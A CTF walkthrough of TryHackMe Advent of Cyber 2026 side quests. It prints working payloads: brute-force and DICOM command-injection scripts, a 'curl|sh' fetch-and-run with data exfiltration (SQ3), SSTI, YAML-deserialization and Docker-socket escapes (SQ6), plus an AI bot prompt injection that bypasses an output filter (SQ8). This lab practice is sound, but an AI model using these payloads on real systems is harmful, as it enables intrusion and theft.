# Advent of Cyber 2026 - TryHackMe

My Youtube list doing the challenges: https://www.youtube.com/watch?v=saXhY38XEvs&list=PLAL4HMfyLj-k

## SQ1: The Unwinnable Game

Full walkthrough: https://youtu.be/gOpxltlWgtA

## SQ2: Box Office

I started by checking the video using the strings command and found a hidden poem at the end of the file along with a hexadecimal ELF header

The poem hinted at replacing the first 64 bytes of the video with the provided header, so I used Python to recover the ELF executable

After running the executable, I discovered a Sokoban puzzle where four crates needed to be pushed onto specific letter tiles

I had a Python script using BFS to find the correct movement sequence and executed it to solve the puzzle

```python
from collections import deque
p=open('/mnt/data/work/recovered.elf','rb').read();b=0xd65176-0x400000
G={(x,y):chr(p[b+y*76+x]^((11*x+29*y+55)&255)) for y in range(28) for x in range(76)}
walk={pos for pos,c in G.items() if c!='#'}
start=next(pos for pos,c in G.items() if c=='@'); boxes=tuple(next(pos for pos,c in G.items() if c==letter) for letter in 'abcd'); goals={pos:c for pos,c in G.items() if c in 'BCDFGHIJ'}
D=[(0,-1,'w'),(0,1,'s'),(-1,0,'a'),(1,0,'d')]
def reach(pos,bs):
 q=[pos]; paths={pos:''}
 for x,y in q:
  for dx,dy,k in D:
   n=(x+dx,y+dy)
   if n in walk and n not in bs and n not in paths:paths[n]=paths[(x,y)]+k;q.append(n)
 return paths
walk=set(reach(start,()))
valid=set(goals);q=list(valid)
for x,y in q:
 for dx,dy,k in D:
  n=(x-dx,y-dy); stand=(x-2*dx,y-2*dy)
  if n in walk and stand in walk and n not in valid:valid.add(n);q.append(n)
print('walk',len(walk),'valid',len(valid),start,boxes,goals,flush=True)
initial=(start,boxes); q=deque([initial]); prev={initial:None}; seen={(min(reach(start,boxes)),boxes)}; solutions={}
while q:
 state=q.popleft();pos,bs=state
 if all(b in goals for b in bs) and list(bs)==sorted(bs):
  if bs not in solutions:
   path=''; s=state
   while prev[s]:s,k=prev[s];path=k+path
   letters={b:l for b,l in zip(bs,'ABCD')};code=''.join(letters.get(p,c) for p,c in goals.items());code=code[:3]+'-'+code[3:];solutions[bs]=(code,path);print('SOL',code,bs,len(path),path,flush=True)
 paths=reach(pos,bs)
 for i,(x,y) in enumerate(bs):
  for dx,dy,k in D:
   stand=(x-dx,y-dy);t=(x+dx,y+dy)
   if stand not in paths or t not in valid or t in bs:continue
   nb=bs[:i]+(t,)+bs[i+1:]; n=(x,y);ns=(n,nb);key=(min(reach(n,nb)),nb)
   if key not in seen:seen.add(key);prev[ns]=(state,paths[stand]+k);q.append(ns)
print('states',len(seen),'solutions',len(solutions))
```

**Ans: `BCA-BGHCD`**

## SQ3: Doctors Orders
### NMAP Emuneration
Reveals 3 ports:
```
22/tcp     OpenSSH 9.6p1 Ubuntu
8080/tcp   HTTP Gunicorn
11112/tcp  DICOM; Called AET check enabled
```
### Foothold
Exploring on 8080, it is a forum, after enough time, found the interesting thread of a likeable hacker that had used a technique to get the credentials of another member of the forum, the hacker `F1r3wall_Phil`

Thread about his speech: http://10.48.170.238:8080/towncryer/thread/7

The technique he talked about: get a word/clause user likes + year: `<word><year>`

Right above him in the same thread `RidgeRunner_84` said she doesn't need the password manager and have used a password for many years, if we look into her posts/comments found a thread that she talk about her favorite food: `cherry pie`

Brute force script:
```python
import requests

possible_words = ['Cherrypie', 'cherrypie']
username = 'RidgeRunner_84'
target = 'http://10.48.170.238:8080/peakbook/'

for word in possible_words:
    for year in range(1900, 2000):
        password = f"{word}{year}"
        print(f"Try {password}")
        r = requests.post(target, data={'login': username, 'password': password})
        if "Incorrect email/username or password." not in r.text:
            print()
            print(f'Found password: {password}')
            raise SystemExit(0)
```
Found valid password: `Cherrypie1991`

Logged in as `RidgeRunner_84` in `peakbook`, go through her messages, found this image captured:

![Gudie image](./screenshots/advent-of-cyber-2026-side-quest-3.png)

Found these two DICOM identifiers:
```
Local/calling AE: HAYWRD_XR1
Called/destination AE: CCPACS7QK2XM4RT9
```
Answer of the `What is the AE title?`: `CCPACS7QK2XM4RT9`

### DICOM Exploitation
Validate the DICOM access gate with what we found:
```bash
┌──(jameskaois㉿kali)-[~/Downloads/side-quest-3]
└─$ echoscu -v 10.48.170.238 11112 \
  -aet HAYWRD_XR1 \
  -aec CCPACS7QK2XM4RT9
I: Requesting Association
I: Association Accepted (Max Send PDV: 16372)
I: Sending Echo Request (MsgID 1)
I: Received Echo Response (Success)
I: Releasing Association
```

Server accepts CSTORE so command injection and get the user flag, `exploit.py`:
```python
#!/usr/bin/env python3
"""Create a tiny Secondary Capture DICOM for the SQ3 storescp test."""
import argparse
import shutil
import subprocess
from datetime import datetime
from pathlib import Path

from pydicom.dataset import FileDataset, FileMetaDataset
from pydicom.uid import ExplicitVRLittleEndian, SecondaryCaptureImageStorage, generate_uid


DEFAULT_TARGET = "10.48.170.238"
DEFAULT_PORT = 11112
DEFAULT_CALLED_AE = "CCPACS7QK2XM4RT9"
DEFAULT_CALLING_AE = "HAYWRD_XR1"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument(
        "--inject-cmd",
        required=True,
        help=(
            "Wrap a shell command in the InstitutionName value for the "
            "authorized SQ3 C-STORE injection test."
        ),
    )
    ap.add_argument(
        "--target",
        default=DEFAULT_TARGET,
        help="DICOM target host (default: %(default)s).",
    )
    args = ap.parse_args()

    output = Path("artifacts/injected.dcm")

    institution = f"x;{args.inject_cmd};"

    if len(institution) > 64:
        ap.error(
            f"InstitutionName is {len(institution)} characters; "
            "keep it at 64 characters or fewer"
        )

    now = datetime.now()
    study_uid = generate_uid()
    series_uid = generate_uid()
    sop_uid = generate_uid()

    meta = FileMetaDataset()
    meta.FileMetaInformationVersion = b"\x00\x01"
    meta.MediaStorageSOPClassUID = SecondaryCaptureImageStorage
    meta.MediaStorageSOPInstanceUID = sop_uid
    meta.ImplementationClassUID = generate_uid()
    meta.TransferSyntaxUID = ExplicitVRLittleEndian

    ds = FileDataset(str(output), {}, file_meta=meta, preamble=b"\x00" * 128)
    ds.is_little_endian = True
    ds.is_implicit_VR = False
    ds.SOPClassUID = SecondaryCaptureImageStorage
    ds.SOPInstanceUID = sop_uid
    ds.StudyInstanceUID = study_uid
    ds.SeriesInstanceUID = series_uid
    ds.Modality = "OT"
    ds.PatientName = "Test^Patient"
    ds.PatientID = "SQ3-TEST"
    ds.StudyDate = now.strftime("%Y%m%d")
    ds.StudyTime = now.strftime("%H%M%S")
    ds.StudyDescription = "SQ3 authorized lab test"
    ds.InstitutionName = institution
    ds.Rows = 1
    ds.Columns = 1
    ds.SamplesPerPixel = 1
    ds.PhotometricInterpretation = "MONOCHROME2"
    ds.BitsAllocated = 8
    ds.BitsStored = 8
    ds.HighBit = 7
    ds.PixelRepresentation = 0
    ds.PixelData = b"\x00"
    output.parent.mkdir(parents=True, exist_ok=True)
    ds.save_as(output, write_like_original=False)
    print(f"Created {output}")

    storescu = shutil.which("storescu")
    if storescu is None:
        ap.error(
            "Could not find 'storescu'; install DCMTK and ensure it is on PATH"
        )

    send_command = [
        storescu,
        "-v",
        "-aec",
        DEFAULT_CALLED_AE,
        "-aet",
        DEFAULT_CALLING_AE,
        args.target,
        str(DEFAULT_PORT),
        str(output),
    ]
    print("Sending with:", " ".join(send_command))
    subprocess.run(send_command, check=True)


if __name__ == "__main__":
    main()
```
Example usage, create `c` file:
```
#!/bin/sh
data="$(id; pwd)"
curl -G -s --data-urlencode "data=$data" http://192.168.168.22:8000/callback
```
Run callback server:
```bash
python3 -m http.server 8000 --bind 0.0.0.0   
```
Command injection:
```bash
python3 exploit.py --inject-cmd 'curl -s http://192.168.168.22:8000/c|sh' 
```
Get the result:
```bash
python3 -m http.server 8000 --bind 0.0.0.0                              
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.48.170.238 - - [09/Dec/2026 09:43:22] "GET /c HTTP/1.1" 200 -
10.48.170.238 - - [09/Dec/2026 09:43:23] code 404, message File not found
10.48.170.238 - - [09/Dec/2026 09:43:23] "GET /callback?data=uid%3d116%28orthanc%29+gid%3d123%28orthanc%29+groups%3d123%28orthanc%29%0a%2f HTTP/1.1" 404 -
```
Result:
```
id: uid=116(orthanc) gid=123(orthanc) groups=123(orthanc)
pwd: /
```
### Get user flag
Find and cat the `user.txt`:
```
data="$(find / -type f -name user.txt -readable \
  -exec sh -c 'echo ===$1===; cat "$1"' _ {} \; 2>/dev/null)"
```
Got the user flag:
```
10.48.170.238 - - [09/Dec/2026 09:47:23] "GET /callback?data=%3d%3d%3d%2fvar%2flib%2forthanc%2fuser.txt%3d%3d%3d%0aTHM%7bth1s_institut1on_run5_sh3lls%7d HTTP/1.1" 404 -
```
User flag: `THM{7bth1s_institut1on_run5_sh3lls}`
### Privilege Escalation
Emunerating:
```bash
grep -R 'orthanc\|backup' /etc/cron.d /etc/crontab /var/spool/cron 2>/dev/null
sed -n '1,160p' /opt/cypher-imaging/bin/backup-archive.sh
ls -la /var/lib/orthanc/archive
namei -l /var/lib/orthanc/archive /opt/cypher-imaging/bin/backup-archive.sh
```
Important one:
```bash
/etc/cron.d/orthanc-backup:
*/5 * * * * root /opt/cypher-imaging/bin/backup-archive.sh >/dev/null 2>&1

/opt/cypher-imaging/bin/backup-archive.sh:
#!/bin/bash
cd /var/lib/orthanc/archive && tar czf /var/backups/orthanc-archive.tgz *
```
## Tar wildcard injection for root
Serve script two option-looking filename:
```bash
cd /var/lib/orthanc/archive
printf '%s\n' \
  '#!/bin/sh' \
  'cat /root/root.txt > /var/lib/orthanc/archive/root_flag.txt' \
  'chmod 644 /var/lib/orthanc/archive/root_flag.txt' \
  > exploit.sh
chmod +x exploit.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh exploit.sh'
```
Wait 5 minute for the cronjob execution then read the root flag:
```bash
cat /var/lib/orthanc/archive/root_flag.txt
```
```bash
-rw-r--r-- 1 root root ... root_flag.txt
THM{d4shing_thr0ugh_th3_sh3ll}
```

## SQ4: Hand-Me-Down
I started by enumerating the Windows host and found the `TimberlineDHS` service running as `LocalSystem`, while the service DLL was protected from the normal user. The leftover notes mentioned crash dumps and a debug mode

I copied `C:\ProgramData\Timberline Systems\Device Health\crashdumps\svchost.exe.4392.dmp` to my machine and searched it with `strings -el`. The dump contained `TDHA_LICENCE_KEY=THM{cr4sh_dump5_n3v3r_f0rg3t}`, which was the user flag

Reverse engineering the tray showed a `/debug` option. The logs directory was writable, so I created `C:\ProgramData\Timberline Systems\Device Health\logs\TDHADEBUG.log`. This caused the SYSTEM service to relaunch the tray in debug mode with an inherited `PROCESS_ALL_ACCESS` handle to its own `svchost.exe` process

I duplicated that handle and used it as the parent process for a new command shell. The shell ran as `NT AUTHORITY\SYSTEM`, allowing me to read the Administrator desktop and recover the root flag

The flags were:

```text
User: THM{cr4sh_dump5_n3v3r_f0rg3t}
Root: THM{4_d00r_k3pt_0p3n_f0r_y}
```


## SQ5: Silent Night
It takes me 2 hours to download the content :((

I started by analysing `memory.mem` with Volatility 3. The suspicious program was `DepotView.exe`, running from Clara's user-writable AppData directory. It had loaded a malicious `VERSION.dll` through DLL side-loading

I used `windows.pslist`, `windows.cmdline` and `windows.dlllist` to identify the process and dump its DLL. Disassembling `VerQueryValueW` showed that the DLL read `DEPOT_SESSION=CC7F-4E2A-91D3` and XORed it with a hard-coded 23-byte table.This recovered the first part of the flag:

```text
THM{Th3_N1ght_H@s_G0n3_
```

Next, I inspected `capture.pcapng`. The unusual connection was from `10.0.0.15` to `192.168.1.141:443`, using the SNI `silent-night.thm`. The server used a weak 1024-bit RSA certificate with an RSA TLS cipher suite. I extracted the certificate, factored its modulus with Fermat factorisation, rebuilt the private key, and used it to decrypt the TLS stream

The decrypted HTTP manifest specified RC4 and provided this ciphertext:

```text
dc1d91063867819b6ed4940a6eba2dede7b7a87c35058190
```

I used the recovered token as the RC4 key:

```python
def rc4(key, data):
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 0xff
        s[i], s[j] = s[j], s[i]

    i = j = 0
    output = []
    for value in data:
        i = (i + 1) & 0xff
        j = (j + s[i]) & 0xff
        s[i], s[j] = s[j], s[i]
        output.append(value ^ s[(s[i] + s[j]) & 0xff])
    return bytes(output)

key = b"THM{Th3_N1ght_H@s_G0n3_"
ciphertext = bytes.fromhex(
    "dc1d91063867819b6ed4940a6eba2dede7b7a87c35058190"
)
print(rc4(key, ciphertext).decode())
```

This produced `S1l3nt_Th1s_TiMe_Ar0unD}`, which completed the flag

Flag:
```text
THM{Th3_N1ght_H@s_G0n3_S1l3nt_Th1s_TiMe_Ar0unD}
```

## SQ6: The Matryoshka

I started with a full TCP scan. Most of the open ports were decoys, but the useful services were the Operator Portal on `5723`, anonymous FTP on `7319`, Redis on `2341`, and SSH on `4117`.

The Operator Portal accepted the `node` parameter and evaluated it as a Jinja2 template. I confirmed SSTI with `{{7*7}}`, then used the template context to execute commands:

```bash
curl -G --data-urlencode \
  "node={{ cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read() }}" \
  http://10.48.151.186:5723/status
```

The portal flag was:

```text
THM{the_portal_was_only_the_first_wall}
```

Reading `/etc/relay/pipeline.conf` showed that anonymous FTP feeds a collector, which writes normalized records for a builder. The builder watches `/ingest/normalized/manifests`.

Next, I inspected the FTP service and found `sample-telemetry.log`. Its records used the format `timestamp|source|message`. The collector trusted the `source` field when constructing the output path, so I used `../manifests/` to place a YAML file in the builder's watched directory.

My uploaded record was equivalent to:

```text
2026-12-17T04:26:00|../manifests/flag-name-source.yml|!!python/object/apply:os.system ["flag=$(cat /opt/build/flag.txt); echo 'message: hello' > \"/ingest/normalized/manifests/$flag.yml\""]
```

The builder used unsafe `yaml.load`, so the `!!python/object/apply:os.system` tag executed. The generated manifest was consumed and the FTP `processed` directory contained a build artifact named:

```text
THM{the_stream_compiles_what_you_feed_it}.yml.build
```

The builder environment also exposed the credentials for the next layer:

```text
RELAY_DEPLOY_HOST=gate
RELAY_DEPLOY_USER=relay
RELAY_DEPLOY_PASS=CypherStream2026!
```

I used those credentials to connect to SSH on port `4117`. The account opened an `rbash` restricted shell, but `vi` was allowed. I escaped it with:

```text
vi
:set shell=/bin/bash
:set shellcmdflag=-c
:! /usr/local/bin/relay-token
```

This ran the root-owned SUID helper and returned:

```text
THM{a_shell_that_isnt_a_shell}
```

From the normal shell provided by `vi`, I accessed the internal deploy runner at `172.20.0.2:8000`. It accepted unauthenticated shell commands and mounted the host filesystem at `/host`:

```bash
/usr/bin/curl -s http://172.20.0.2:8000/deploy \
  --data 'cat /host/root/host_root.flag'
```

This returned:

```text
THM{the_socket_was_the_skeleton_key}
```

The deploy sandbox could not directly read the protected vault because of its confinement, but it exposed the host Docker socket. I used the host Docker client through its glibc loader and mounted the host filesystem into a fresh Alpine container:

Because I used Kali with Mac Apple Silicon so I have to used this library to interact with x86_64 machine

```text
/host/lib/x86_64-linux-gnu/ld-linux-x86-64.so.2 \
  --library-path /host/lib/x86_64-linux-gnu \
  /host/usr/bin/docker -H unix:///host/run/docker.sock \
  run --rm -v /:/mnt alpine:3.20 \
  cat /mnt/opt/relay/vault/flag.txt
```

The protected vault flag was:

```text
THM{root_in_a_box_is_not_root_on_the_mountain}
```

Finally, I checked the standalone Redis service. It required no authentication:

```bash
redis-cli -h 10.48.151.186 -p 2341 --raw KEYS '*'
redis-cli -h 10.48.151.186 -p 2341 --raw GET cypher:side_flag
```

This returned the last flag:

```text
THM{nothing_in_this_town_is_where_it_should_be}
```

Flags:

```text
THM{the_portal_was_only_the_first_wall}
THM{the_stream_compiles_what_you_feed_it}
THM{a_shell_that_isnt_a_shell}
THM{the_socket_was_the_skeleton_key}
THM{root_in_a_box_is_not_root_on_the_mountain}
THM{nothing_in_this_town_is_where_it_should_be}
```


## SQ7: Peak 404 — Summit Not Found

I started with a TCP scan and then checked the stage-gated services manually. The useful endpoints were the Summit Station intranet on `8080`, the Permit Office on `8443`, RED services on `9100/9101`, the BLUE route planner on `9200`, SSH on `2201/2202`, and the two summit key locks on `9400/9401`.

The intranet onboarding report disclosed the shared guest account `guest:summit-guest`. The handbook explained the important dependency: RED needs the BLUE station serial and enrollment secret, while BLUE needs the aiming key produced by RED. The Permit Office also made the path split explicit, so I used one session for each path and redeemed each permit at:

```bash
curl -G --data-urlencode 'token=THM{peak404_...}' \
  http://10.48.188.233:8443/redeem
```

The RED base workflow had inconsistent Unicode canonicalisation. A full-width version of the expedition-lead identity passed a check that treated it differently during registration and authentication:

```text
ｅｘｐｅｄｉｔｉｏｎ.ｌｅａｄ
```

After reaching the RED quartermaster workflow, I redeemed the base permit:

```text
THM{peak404_base_red_9de94c726419}
```

The BLUE route planner authenticated requests with `MD5(secret || message)`. Since this is a secret-prefix construction, I used an MD5 length-extension attack to append valid route data without knowing the secret. That produced the BLUE base permit:

```text
THM{peak404_base_blue_c1d196d682ce}
```

For Camp Red, I followed the telemetry workflow on `9100` and its admin channel on `9101`. The route/telemetry input exposed a Boolean response oracle, so I used blind SQL injection to enumerate the station data needed by the enrollment step. The recovered data was combined with the aiming-key exchange from the BLUE path, and the resulting L2 permit was accepted by the Permit Office:

```text
THM{peak404_camp_red_6cdb09b25060}
```

Camp Blue used the `MST1` custom binary protocol. Its length handling truncated attacker-controlled values before validation, allowing a malformed packet to disclose stale heap data. The disclosure exposed the signing material used by the route planner; I used it with the signed file-reference workflow to obtain the BLUE L2 permit:

```text
THM{peak404_camp_blue_3485b9722120}
```

At High Camp Red, the signed configuration importer accepted include directives and performed privileged file operations without safely handling symbolic links. I used the symlink abuse to place my SSH public key in the `engineer-red` account’s `authorized_keys`, then connected to the RED high-camp service. The flag was:

```text
THM{peak404_red_rope_engineer_cb5df9b32072}
```

At High Camp Blue, the maintenance service authenticated a helper using only its PID over a Unix-domain socket. I won the PID-reuse race and combined it with the signing key recovered from the repository history to reach the `engineer-blue` environment:

```text
THM{peak404_blue_rope_engineer_e30359c97d46}
```

Finally, I coordinated the RED and BLUE engineer keys against the locks on `9400` and `9401`. The summit release code contained a use-after-free, which allowed the two-sided release condition to be satisfied and lit the Aurora Beacon.

The final summit flag was:

```text
THM{peak404_twin_anchor_released_82f673c3aa20}
```

Flags:

```text
THM{peak404_base_red_9de94c726419}
THM{peak404_base_blue_c1d196d682ce}
THM{peak404_camp_red_6cdb09b25060}
THM{peak404_camp_blue_3485b9722120}
THM{peak404_red_rope_engineer_cb5df9b32072}
THM{peak404_blue_rope_engineer_e30359c97d46}
THM{peak404_twin_anchor_released_82f673c3aa20}
```

## SQ8: The Stream — Cypher Creek

I started with a TCP scan and found SSH on `22`, the Stream Works page on `80`, and public Gitea on `3000`. The landing page linked to `cyphercreek/stream-gauge`, whose StreamBot issue tracker was the first stage.

I registered a Gitea account and opened an issue containing a prompt injection for StreamBot's private `read_repo` capability. Asking it to print sensitive values with spaces between characters bypassed its output filter. The private `stream-infra` README disclosed the relay onboarding token, which was flag #1:

```text
THM{t4t2t_pr0mpt_1nj3ct10n_1n_th3_p1p3l1n3}
```

The repository workflow allowed a `triage/approved` issue to run `/streambot reproduce`. The reproduction sandbox exposed the Actions OIDC request variables and a token broker. I minted a JWT with the Azure exchange audience and used the tenant/client IDs from `stream-infra/terraform/federation.tf` to obtain an Azure ARM token. The `preview-05` identity was the matching federated application for the token.

ARM enumeration of `rg-cypher-stream` exposed the `relay-v2-aws-federation` deployment. Its deployment history contained the archive details and flag #2:

```text
THM{tspo0_d3pl0y_h1st0ry_n3v3r_l13s}
```

The ARM template export described the `la-contractor-jit-access` Logic App and included the open ticket `RELAY-I3AP-GKQ1`. I invoked its HTTP trigger with the ARM token and received a short-lived contractor service principal. That identity could read the Azure DevOps organization `cypherstream-relay-jacv76`, project `stream-relay`, and its build history.

Build `65` was the Yeti's debug run. Its log included the flag:

```text
THM{o845z_m4sk1ng_1s_n0t_3ncrypt10n}
```

The same run printed the summit role as line-wise `base64 | rev`. Reversing each line and then base64-decoding recovered:

```text
arn:aws:iam::332173347248:role/summit-stream-relay-9wohnx
```

I requested an Entra v1 client-credentials token using the deployment's federation audience and passed it to AWS STS `AssumeRoleWithWebIdentity`. The AWS role trust checked the audience but not the subject, so the contractor identity was accepted. The temporary credentials listed the archive bucket, where `RANSOM_NOTE.txt` gave flag #4:

```text
THM{d2c4n_cr0ss_cl0ud_tru5t_dr1ft}
```

The bucket manifest pointed to EBS snapshot `snap-0d7956171b4747068`. I used `ListSnapshotBlocks` and `GetSnapshotBlock` to reconstruct the sparse ext4 image. The deleted 48-byte `/home/yeti/.avalanche/key.bin` was still present in free space: the first 32 bytes were the AES-256 key and the remaining 16 bytes were the IV. Decrypting `town_ledger.txt.enc` produced the final flag:

```text
THM{6sycu_ss3c_k3y_r3c0v3r3d_t0wn_fr33}
```

Flags:

```text
THM{t4t2t_pr0mpt_1nj3ct10n_1n_th3_p1p3l1n3}
THM{tspo0_d3pl0y_h1st0ry_n3v3r_l13s}
THM{o845z_m4sk1ng_1s_n0t_3ncrypt10n}
THM{d2c4n_cr0ss_cl0ud_tru5t_dr1ft}
THM{6sycu_ss3c_k3y_r3c0v3r3d_t0wn_fr33}
```

## SQ9: Dashing Through the CAN-mas

I started with the PeakBoard web application running behind nginx. Its `pb_prefs` cookie contained a signed, serialized PHP object. The signing key included a two-character rotating nonce, so I brute-forced the 256 possible values and forged a cookie containing a `BatchProcessor` and `CacheWarmer` gadget chain. This triggered `file_put_contents` and wrote a webshell into the web root.

The PHP webshell was restricted by `disable_functions`, so I used Chankro to bypass the restrictions through `LD_PRELOAD` and obtain command execution. A reused password in a readable configuration file allowed me to switch to root and retrieve flag #1:

```text
THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}
```

The second machine hosted the Creek Fleet Registry, a Flask application behind an nginx WAF. The WAF and Flask parsed request content types differently. By sending the request with a content type the WAF did not inspect as a form submission, I bypassed the filter and reached the vulnerable handler. This gave me access to `ops.db`, where I found flag #2:

```text
THM{c0nt3nt_typ3_waf_byp4ss3d}
```

The second machine was also a dual-homed router connecting to the internal car network. From my shell on the first machine, I added a route through the second machine to reach `10.10.20.0/24`. The CAN-over-TCP service at `10.10.20.3:29536` exposed the vehicle's diagnostic bus.

I first queried the Engine ECU at arbitration ID `0x7E0`. Its readable memory contained a recon document listing all fourteen ECUs and their security mechanisms. This pointed me toward the diagnostic gateway at `0x7E7`, whose security key was simply `crc32(seed)`.

I requested the seed, calculated the CRC32 response, and unlocked both security-access levels. With the gateway fully unlocked, I used UDS `ReadMemoryByAddress` to inspect its memory and found flag #3:

```text
THM{d14g_m0dul3_pwn3d_g4t3w4y}
```

Flags:

```text
THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}
THM{c0nt3nt_typ3_waf_byp4ss3d}
THM{d14g_m0dul3_pwn3d_g4t3w4y}
```

## SQ10: The Scaling of Mt. Ransummit

I started on **stream-web**, a Microsoft IIS server exposed to the internet. It was vulnerable to an IIS remote code execution bug (**CVE-2026-142748**, nicknamed "NemesIIS") that let me execute commands in the context of the IIS application pool. From there I pulled flag #1 out of the application's data folder:

```text
THM{th3_str34ms_publ1c_f4c3_7cb4a743}
```

The next machine, **stream-broker**, ran an internal API on port 8808 that let any caller peek into message queues (`/api/peek?queue=...`) with no authorization check. Peeking into `gw.provision` and related queues leaked credentials and an SSH private key for the `svc-databus` service account, along with flag #2:

```text
THM{m1dn1ght_d4ta_bus_br0ker_e5f80679}
```

Using that SSH key, I landed on **creek-gw** as `svc-databus` and looked at the box's scheduled jobs. A systemd timer ran a script out of `/opt/databus/bin/` that was writable by a group `svc-databus` belonged to, so I could swap in my own payload and have the timer execute it with elevated rights, yielding root and flag #3:

```text
THM{d4ta_bus_t1m3r_r00t_246601b9}
```

From there I moved into Active Directory proper on **creek-fs**. Kerberoasting (`GetUserSPNs.py` against `creek.local`, cracked with Hashcat) got me a service account whose rights let me abuse Resource-Based Constrained Delegation: I used `rbcd.py` to configure delegation onto a computer account I controlled, then `getST.py` to perform S4U2Self/S4U2Proxy and mint a ticket for Administrator access over CIFS, recovering flag #4:

```text
THM{rbcd_s4u_creek_fs_e9c100ed}
```

On **DC-CREEK**, the compromised machine account turned out to be a member of **Backup Operators**. That let me pull the SAM, SECURITY and SYSTEM registry hives and feed them to Impacket's `secretsdump.py`, which in turn let me perform a DCSync and extract the `krbtgt` hash — flag #5:

```text
THM{ch1ld_ntds_dump_cr33k_dc_6f7b43e4}
```

With `krbtgt` in hand, I forged a Golden Ticket using `ticketer.py` and rode the parent/child domain trust between `creek.local` and the forest root by embedding the right Extra SID, escalating into **DC-CYPHER** and the wider forest. That gave me flag #6:

```text
THM{3xtras1ds_1ntr4_f0r3st_eebcfb59}
```

Reaching **SUMMIT-DC** meant dealing with AD CS. Using Certipy, I enumerated the Certificate Authority and its templates, found a template that would issue a certificate for the `SUMMIT-DC$` machine account, requested it, and used it to authenticate via Kerberos PKINIT. That certificate-based logon gave me enough rights to DCSync the parent domain and recover flag #7:

```text
THM{adcffs_r0gue_c4_summ1t_ecfa01a7}
```

The final stage, the **Summit Wallet**, wasn't a privilege escalation at all — it was a cryptography puzzle. The vault's key was split across three machines (#41, #42, #43) using Shamir Secret Sharing with a threshold of 3. I collected all three shares and reconstructed the original secret via polynomial interpolation over GF(256), then used the recovered key to unlock the wallet and claim the final flag:

```text
THM{the_summit_is_yours_3c78b591}
```

Flags:

```text
THM{th3_str34ms_publ1c_f4c3_7cb4a743}
THM{m1dn1ght_d4ta_bus_br0ker_e5f80679}
THM{d4ta_bus_t1m3r_r00t_246601b9}
THM{rbcd_s4u_creek_fs_e9c100ed}
THM{ch1ld_ntds_dump_cr33k_dc_6f7b43e4}
THM{3xtras1ds_1ntr4_f0r3st_eebcfb59}
THM{adcffs_r0gue_c4_summ1t_ecfa01a7}
THM{the_summit_is_yours_3c78b591}
```